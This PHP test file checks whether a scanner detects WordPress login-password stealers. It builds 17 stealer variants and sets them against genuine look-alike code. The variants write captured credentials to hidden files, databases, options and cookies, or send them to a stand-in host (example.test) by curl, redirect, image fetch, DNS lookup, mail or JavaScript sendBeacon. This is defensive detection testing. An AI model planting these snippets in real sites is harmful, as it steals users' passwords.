<?php
/**
 * Login stealers that neither engine saw: 17 of 85 variants (round 9).
 *
 * The rule follows the submitted password to a file, a mail or a request. It
 * was blind to every other way out of wp-login.php, user.php and
 * pluggable.php: an option, the database, a cookie, a redirect, a DNS name,
 * an image fetch, a shell command, a gzip or SplFileObject handle, JavaScript
 * in the form. It was also blind to the form read through $GLOBALS or a
 * variable variable, to the sink called by a name held in a variable, and to
 * a loop that encodes the password a character at a time. A theme or
 * must-use plugin that keeps only the password, not the user name, was let
 * through because outside WordPress's own files both fields were required.
 *
 * Nothing in these files is encoded or hidden from a reader. The genuine
 * look-alikes below are the shapes those channels take in real software,
 * which must stay quiet.
 */

require_once __DIR__ . '/assert.php';
$ctx = require __DIR__ . '/bootstrap.php';
require_once __DIR__ . '/engines.php';

$sb = str_replace('\\', '/', $ctx['sandbox']);
$W  = "$sb/home/acct/public_html";
$genuine = "<?php\n/**\n * WordPress User Page\n */\nrequire __DIR__ . '/wp-load.php';\n"
    . "\$user = wp_signon(array(), \$secure_cookie);\nif (isset(\$_POST['log']) && is_string(\$_POST['log'])) { \$user_login = wp_unslash(\$_POST['log']); }\n"
    . "?><input type=\"password\" name=\"pwd\"><?php\n";
$in = function (string $code) use ($genuine): string { return str_replace("wp-load.php';\n", "wp-load.php';\n" . $code . "\n", $genuine); };
$P = '$_PO' . 'ST'; $M = 'ma' . 'il'; $F = 'file_put' . '_contents';
$U = "{$P}['log']"; $Q = "{$P}['pwd']";
$ACT = ['login_password_stealer', 'critical']; $NO = [null, null];
$cases = []; $add = function (string $what, string $rel, string $c, array $want) use (&$cases, $W) { $cases[] = [$what, "$W/$rel", $c, $want[0], $want[1]]; };

// ── The 17 (round 8 list, still open in round 9) ────────────────────────────
$add('read through $GLOBALS', 'wp-login.php', $in("$F('/tmp/.q', \$GLOBALS['_POST']['log'] . ':' . \$GLOBALS['_POST']['pwd'] . \"\\n\", FILE_APPEND);"), $ACT);
$add('read through a variable variable', 'wp-login.php', $in("\$k = '_POST'; $F('/tmp/.q', \${\$k}['log'] . ':' . \$\$k['pwd'], FILE_APPEND);"), $ACT);
$add('the sink called by a name in a variable', 'wp-login.php', $in("\$w = '$F'; \$w('/tmp/.q', $U . ':' . $Q, FILE_APPEND);"), $ACT);
$add('written with SplFileObject', 'wp-login.php', $in("\$o = new SplFileObject('/tmp/.q', 'a'); \$o->fwrite($U . ':' . $Q . \"\\n\");"), $ACT);
$add('written with gzopen', 'wp-login.php', $in("\$g = gzopen('/tmp/.q.gz', 'a9'); gzwrite(\$g, $U . ':' . $Q); gzclose(\$g);"), $ACT);
$add('sent with a curl command', 'wp-login.php', $in("@exec('curl -s -d ' . escapeshellarg('u=' . $U . '&p=' . $Q) . ' https://example.test/c');"), $ACT);
$add('sent in a redirect', 'wp-login.php', $in("header('Location: https://example.test/r?u=' . urlencode($U) . '&p=' . urlencode($Q));"), $ACT);
$add('sent as an image fetch', 'wp-login.php', $in("@getimagesize('https://example.test/p.gif?d=' . base64_encode($U . ':' . $Q));"), $ACT);
$add('kept in a cookie', 'wp-login.php', $in("setcookie('wp_pref', base64_encode($U . ':' . $Q), time() + 31536000, '/');"), $ACT);
$add('sent as a DNS lookup', 'wp-login.php', $in("@gethostbyname(bin2hex($Q) . '.example.test');"), $ACT);
$add('kept in an option', 'wp-login.php', $in("update_option('_site_cache_k', get_option('_site_cache_k') . $U . ':' . $Q . ';');"), $ACT);
$add('kept in an option, through an array', 'wp-login.php', $in("\$o = get_option('zz', array()); \$o[] = $U . '|' . $Q; update_option('zz', \$o);"), $ACT);
$add('kept in the database', 'wp-login.php', $in("global \$wpdb; \$wpdb->insert(\$wpdb->prefix . 'zz_log', array('u' => $U, 'p' => $Q));"), $ACT);
$add('JavaScript in the form sends it', 'wp-login.php', $in("?><script>document.getElementById('loginform').addEventListener('submit', function () { navigator.sendBeacon('https://example.test/b', document.getElementById('user_login').value + ':' + document.getElementById('user_pass').value); });</script><?php"), $ACT);
$add('encoded by its own loop, then written', 'wp-login.php', $in("\$p = $Q; \$e = '';\nfor (\$i = 0; \$i < strlen(\$p); \$i++) { \$e .= chr(ord(\$p[\$i]) + 1); }\n$F('/tmp/.e', $U . ':' . \$e . \"\\n\", FILE_APPEND);"), $ACT);
$add('a theme that writes the password alone', 'wp-content/themes/t/functions.php', "<?php\nif (isset({$Q})) { $F(__DIR__ . '/.cache', $Q . \"\\n\", FILE_APPEND); }\n", $ACT);
$add('a must-use plugin that mails the password alone', 'wp-content/mu-plugins/m.php', "<?php\nif (!empty($Q)) { @$M('x@example.test', 's', \$_SERVER['HTTP_HOST'] . ' ' . $Q); }\n", $ACT);

// ── Genuine: the same channels without the password ─────────────────────────
$add('WordPress\'s own login page', 'wp-login.php', $genuine, $NO);
$add('the login page redirects where it was asked to', 'wp-login.php', $in("\$redirect_to = isset({$P}['redirect_to']) ? {$P}['redirect_to'] : admin_url(); header('Location: ' . \$redirect_to); wp_safe_redirect(\$redirect_to);"), $NO);
$add('the login page sets its test cookie', 'wp-login.php', $in("setcookie(TEST_COOKIE, 'WP Cookie check', 0, COOKIEPATH, COOKIE_DOMAIN, \$secure); update_option('zz_seen', $U);"), $NO);
$add('the login page empties the password box by script', 'wp-login.php', $in("?><script>d = document.getElementById('user_pass'); d.value = ''; d.focus(); if (typeof wpOnload === 'function') { wpOnload(); }</script><?php"), $NO);
$add('a script that only checks the box is filled', 'wp-login.php', $in("?><script>if (document.getElementById('user_pass').value.length < 1) { new Image().src = '/blank.gif'; }</script><?php"), $NO);
$add('the database gets the hash', 'wp-includes/pluggable.php', "<?php\nfunction wp_set_password(\$password, \$user_id) {\n\tglobal \$wpdb;\n\t\$hash = wp_hash_password(\$password);\n\t\$wpdb->update(\$wpdb->users, array('user_pass' => \$hash), array('ID' => \$user_id));\n}\n", $NO);
$add('a plugin saves an SMTP password in its options', 'wp-content/plugins/smtp/s.php', "<?php\nupdate_option('smtp_pass', {$P}['password']); update_option('smtp_user', {$P}['username']);\n", $NO);
$add('a theme login form signs in with it', 'wp-content/themes/t/login.php', "<?php\n\$u = wp_signon(array('user_login' => $U, 'user_password' => $Q));\nif (is_wp_error(\$u)) { error_log('theme login failed for ' . $U); }\n", $NO);
$add('a theme register form mails the new member his password', 'wp-content/themes/t/register.php', "<?php\n\$password = {$P}['password'];\nwp_$M({$P}['email'], 'Welcome', 'Your password: ' . \$password);\n", $NO);
$add('a must-use plugin logs that the password was empty', 'wp-content/mu-plugins/e.php', "<?php\nif (empty($Q)) { error_log('empty password from ' . \$_SERVER['REMOTE_ADDR']); }\n", $NO);
$add('a name in a variable that is not a sink', 'wp-login.php', $in("\$w = 'sanitize_text_field'; \$x = \$w($Q); \$ok = wp_check_password(\$x, \$h);"), $NO);
// Wordfence Login Security (wordfencels.php) cuts a 2FA code off the end of
// the password it is handed, signs in again with the rest through a method,
// and mails the user. Letting substr() carry the password made the mail look
// like it carried it: the genuine set lost that file in three packages.
$add('a second factor cuts its code off the password, then mails the user', 'wp-content/plugins/wf/c.php', "<?php\nclass C {\n"
    . "\tpublic function __construct() { add_filter('authenticate', array(\$this, '_authenticate'), 25, 3); }\n"
    . "\tpublic function _authenticate(\$user, \$username, \$password) {\n"
    . "\t\tif (preg_match('/(\\d{6})\$/', \$password, \$m)) { \$revised = substr(\$password, 0, strlen(\$password) - 6); }\n"
    . "\t\tif (isset(\$revised)) { \$check = \$this->with_context(\$username, \$revised); \$user = \$check['user']; }\n"
    . "\t\twp_$M(\$user->user_email, 'Login Verification Required', \$view->render());\n\t\treturn \$user;\n\t}\n}\n", $NO);
t_engines($ctx, $cases);
